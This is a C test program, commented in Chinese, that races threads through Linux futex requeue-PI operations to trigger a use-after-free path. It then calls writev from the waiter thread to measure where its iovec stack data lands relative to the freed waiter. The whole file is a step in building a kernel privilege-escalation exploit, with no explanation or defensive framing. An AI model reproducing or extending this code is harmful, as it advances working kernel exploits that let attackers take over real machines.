/* uaf7_test.c — EDEADLK 后 waiter 线程调 writev，测量 iovstack 与 W 的栈距离 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <sys/uio.h>
#include <linux/futex.h>
#include <time.h>

static volatile uint32_t *f_target,*f_wait,*f_chain;
static volatile int waiter_ready, owner_started, waiter_waiting, do_writev;
static int pipefd[2];

static long fop(volatile uint32_t *u,int op,uint32_t val,void*to,void*u2,uint32_t v3){
  return syscall(SYS_futex,u,op,val,to,u2,v3);
}

static void *waiter_thread(void *x){
  (void)x;
  fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  waiter_ready=1;
  while(!owner_started) usleep(1000);
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); ts.tv_sec+=1;
  waiter_waiting=1;
  long w=fop(f_wait,FUTEX_WAIT_REQUEUE_PI,0,&ts,(void*)f_target,0);
  printf("waiter wait ret=%ld errno=%d tid=%d\n",w,errno,gettid());
  while(!do_writev) usleep(1000);
  struct iovec iov[8];
  char buf[64]; memset(buf,'A',sizeof buf);
  for(int i=0;i<8;i++){ iov[i].iov_base=buf; iov[i].iov_len=8; }
  ssize_t n = writev(pipefd[1], iov, 8);
  printf("waiter writev n=%zd errno=%d\n", n, errno);
  return NULL;
}

static void *owner_thread(void *x){
  (void)x;
  fop(f_target,FUTEX_LOCK_PI,0,NULL,NULL,0);
  while(!waiter_ready) usleep(1000);
  owner_started=1;
  long lch=fop(f_chain,FUTEX_LOCK_PI,0,NULL,NULL,0);
  printf("owner lock chain ret=%ld\n",lch);
  return NULL;
}

int main(void){
  if(pipe(pipefd)) return 1;
  f_target=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_wait  =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_chain =mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  *f_target=0;*f_wait=0;*f_chain=0;
  pthread_t tw,to;
  pthread_create(&tw,NULL,waiter_thread,NULL);
  pthread_create(&to,NULL,owner_thread,NULL);
  while(!waiter_waiting||!owner_started) usleep(1000);
  usleep(100000);
  long r=fop(f_wait,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_target,0);
  printf("REQUEUE ret=%ld errno=%d\n",r,errno);
  sleep(2);
  do_writev=1;
  sleep(1);
  printf("done\n");
  return 0;
}
